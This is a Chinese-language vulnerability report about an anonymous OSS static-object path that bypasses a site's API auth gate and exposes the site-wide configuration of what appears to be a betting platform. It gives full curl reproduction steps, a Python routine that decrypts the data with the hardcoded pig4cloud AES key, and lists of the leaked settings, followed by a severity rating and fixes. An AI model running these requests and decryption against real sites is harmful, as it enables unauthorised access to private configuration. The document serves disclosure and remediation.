# 静态对象通道绕过 /hall/api 动态侧业务门：零凭据读整站聚合配置

## 一句话

同一命名空间下有两套读取路径：

- **动态侧**（`GET /hall/api/backstage/system/status`，打 api_domain）→ 零 token 只给
  `200 / 90B {"errorCode":4100402,"code":402,"msg":"操作失败，请联系客服"}`，业务门拒；
- **静态侧**（`GET /hall/api/backstage/system/status/currency/CNY/language/zh.json`，打 :7988 的 OSS 桶边缘）
  → 零 token 给 `200 / 39104B` 全量配置密文，解出明文 8 大子配置。

**结论**：:7988 边缘是 OSS **对象语义**（不是应用网关），对象键是一条完全绕开 handler/鉴权的独立读取路径；
只要对象键写对（必须带 kRe 生成的参数段），业务门就不存在。前端硬编码 pig4cloud 默认密钥
`b"thanks,pig4cloud"`（AES-128-ECB / PKCS7，先 base64）即可解出明文 —— 该加密不构成访问控制。

## 前置条件

- **零账号、零 token、零 Cookie**（脚本里不发送任何 token 头）。
- 只需 6 个常见浏览器请求头（UA / Accept / Accept-Language / Accept-Encoding: identity / Connection / Referer 之类）。
- 对象键**必须**含 kRe 生成的参数段 `/currency/CNY/language/zh`；去掉参数段的裸 `.json` 恒 404/310B。
- 解码需 `pycryptodome`：`base64.b64decode(body)` → `AES.new(b"thanks,pig4cloud", ECB).decrypt` → `unpad(PKCS7)` → `json.loads`。

## 复现步骤

### 0) 先做两组对照（否则无法区分"命中"与"桶级通配/统一伪造 200"）

```bash
H='<main-host>:7988'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 阳性对照：站点公开静态件（信道、解码链正常）
curl -sk --noproxy '*' --resolve "$H:7988:<IP>" \
  "https://$H/cocos/config_data.json" -H "User-Agent: $UA" -D - -o /dev/null
# 期望 200 / ~5120B / etag 与 md5(body) 一致

# 阴性对照：随机对象键（排除桶级通配）
curl -sk --noproxy '*' --resolve "$H:7988:<IP>" \
  "https://$H/hall/api/agent/qaRnd53349/default.json" -H "User-Agent: $UA" -D - -o /dev/null
# 期望 404 / 310B / 固定 ETag EFC88B8CF48643A977DEE8EBEE5AAE3E
```

### 1) 六个静态对象（全部匿名 200）

```bash
for p in \
 "/hall/api/agent/promote/config/sensitiveData/currency/CNY/language/zh.json?v=1794124135" \
 "/hall/api/agent/promote/config/publicConfig/currency/CNY/language/zh.json?v=1794124135" \
 "/hall/api/agent/promote/config/agentMode/currency/CNY/language/zh.json?v=1794012835" \
 "/hall/api/agent/promote/config/defaultAgentMode/currency/CNY/language/zh.json?v=1794119815" \
 "/hall/api/agent/promote/config/index/language/zh.json?v=1794124135" \
 "/hall/api/backstage/system/status/currency/CNY/language/zh.json?v=1794153715" ; do
  curl -sk --noproxy '*' --resolve "$H:7988:<IP>" "https://$H$p" \
    -H "User-Agent: $UA" -H 'Accept-Encoding: identity' -D h.txt -o b.bin \
    -w "$p  %{http_code} %{size_download}\n"
  grep -i '^etag:' h.txt
  md5sum b.bin   # ETag（去引号、大写）必须与 md5(body) 逐字节相等 → 证明是 OSS 静态对象
done
```

实测档位（全部 200，`Server: PWS/8.3.1.0.8`，`content-type: application/json`）：

| 对象 | 字节 | 说明 |
|---|---|---|
| `agent/promote/config/sensitiveData/...` | 11736 | 代理后台 7 组 100 个功能开关 |
| `agent/promote/config/publicConfig/...` | 492 | 最小可判定对象 |
| `agent/promote/config/agentMode/...` | 876 | agent_id + 9 类目 maxCommissionRate |
| `agent/promote/config/defaultAgentMode/...` | 236 | |
| `agent/promote/config/index/language/zh.json` | 2112 | 20 级代理分成门槛（LV20=8 亿）+ 分享素材 URL |
| `backstage/system/status/...` | 39104 | 整站聚合配置，886 叶子 / 8 大子配置 |

### 2) 解码

```python
import base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
def dec(raw: bytes) -> dict:
    ct = base64.b64decode(raw)
    pt = unpad(AES.new(b"thanks,pig4cloud", AES.MODE_ECB).decrypt(ct), 16)
    return json.loads(pt)          # {"code":1,"msg":"返回成功","data":{...}}
```

实测 6/6 全部解出 `code:1`；无需 gzip 层。

### 3) 绕门判据（本漏洞的核心，必须实测不要引用）

```bash
# 静态侧：39104B 全量密文
curl -sk "$H/..." -o static.bin -w 'static %{http_code} %{size_download}\n'

# 动态侧（同 header 集、零 token，打 api_domain）
curl -sk --noproxy '*' "https://<api_domain>/hall/api/backstage/system/status" \
  -H "User-Agent: $UA" -H 'siteCode: <sc>' -H 'currency: CNY' -H 'language: zh' \
  -H 'platformType: 1' -H 'x-data-mode: plain' -w '\ndyn %{http_code} %{size_download}\n'
# 期望 200 / 90B
# {"errorCode":4100402,"code":402,"msg":"操作失败，请联系客服"}  且响应头 x-env-go-biz-backstage: 0
```

### 4) 证明边缘是 OSS 对象语义（而非应用网关）

```bash
curl -sk -X POST "https://$H/hall/api/backstage/system/status" \
  -H 'Content-Type: application/json' -d '{}' -D - -o err.xml
# 期望 405 / application/xml：
# <Error><Code>MethodNotAllowed</Code><ResourceType>Object</ResourceType><HostId>...</HostId></Error>
```

另外同内容可换站点自有桶直读（`https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com/<同路径>`），
大小与 ETag 与 :7988 逐字节相同、`Server: AliyunOSS`。

## 判据表

| 响应 | 语义 |
|---|---|
| 200 + 可解密 `code:1` + ETag==md5(body) | **成立**：OSS 静态对象匿名可读 |
| 200 + `{"code":0/占位}` 或解不开（unpad 失败） | 打到了动态 handler 的密文信道（chipher），不是本条静态路径 |
| 404 / 310B（固定 ETag `EFC88B8C…`） | 对象键错（漏了 kRe 参数段）或对象不存在 |
| 200 但无 ETag / ETag≠md5(body) | 边缘是动态反代，静态路径不成立 |
| 403 / 000 | 边缘 ACL / 通道问题，先做阳性对照再判阴性 |

## 失败常见原因（按概率）

1. **把参数段写掉**：`.../sensitiveData.json` 或 `.../system/status.json` 恒 404/310B；
   必须 `.../sensitiveData/currency/CNY/language/zh.json`。
2. **以为要带 `.gzip.json`**：这两族对象只以 `.json` 形态存在（`.gzip.json` 是 guestHome 族专属），
   换后缀只会 404。
3. **把 `?v=` 当对象键**：`v` 只是缓存击穿参数，去掉仍 200 同 ETag；真正的键是路径里的参数段。
4. **发 token 头**：本族部分接口填随机 token 会被网关 410099 拦；静态对象路径应**整字段不发**。
5. **只发 POST**：会得 405 `MethodNotAllowed`（OSS 对象只接受 GET/HEAD），别当成"未挂载"。
6. **乱序参数段**：`/language/zh/currency/CNY/...` 之类顺序变化不匹配对象键，仍 404。

## 解出来的真值（价值面）

- `homeGetSysInfo`：整站登录/注册与多重验证开关矩阵（`deviceIdSecurityVerify` 七项
  deviceIdEmail/GoogleAuth/LoginPasswd/PassQuestion/Phone/ThirdPartyLogin/WithdrawPasswd 全为 1、
  `autoVisitorLogin`、`clubSecurityVerify`）。
- `financeSetting`：账户明细/投注/充值单/提现单/报表的每日查询频次上限（90/45/45/90/90）、`payRewardSwitch`、`activeRewardRule`。
- `userVipConfig`（CNY/VND 两套 VIP 门槛）、`yuebaoGetSetting`（年化/日化/起投/规则全文）、`pureAgentConfig`。
- `agent/promote/config/index`：20 级代理分成门槛表（LV1=0 → LV20=800000000）+ 分享素材/二维码参数。
- `agent/promote/config/sensitiveData`：7 组 100 个代理后台功能可见性开关。
- `agent/promote/config/agentMode`：agent_id=10003 + 9 类目 `maxCommissionRate` 上限。

## 边界（诚实划界，别升级定性）

- 明文全量 grep：`merch_agent_id` / `channelId` / `merchCode` / `sign_key` / `signKey` / `merchant`
  命中数**全为 0**；无 IP、无 JDBC/Redis/MySQL 连接串、无 accessKey/secret/password 明值
  （password 类键均 0/1 开关）。
- `homeGetSysInfo.token` 是全站长期使用的**公开静态游客 token**（前端兜底值），不是密钥；
  32hex 值均为 geetest 站点级 `captcha_id`（前端必见）。
- 因此定级 **medium**：配置面 + 安全控制矩阵泄露 + 绕过业务门，**不含凭据、未升级为资金/凭据类**。

## 修复面

- 不要把业务配置的**密文**发布到站点自有 CDN/OSS 桶的同一命名空间；静态对象与 API 路径必须在边缘层分离。
- 若必须静态分发，改用服务端按用户签发的短期 token / 每人一份的派生密钥，不要用前端硬编码密钥。
- 桶策略禁止匿名 GetObject（`<bucket>-<siteCode>-ppp` 这类命名规则极易被枚举）。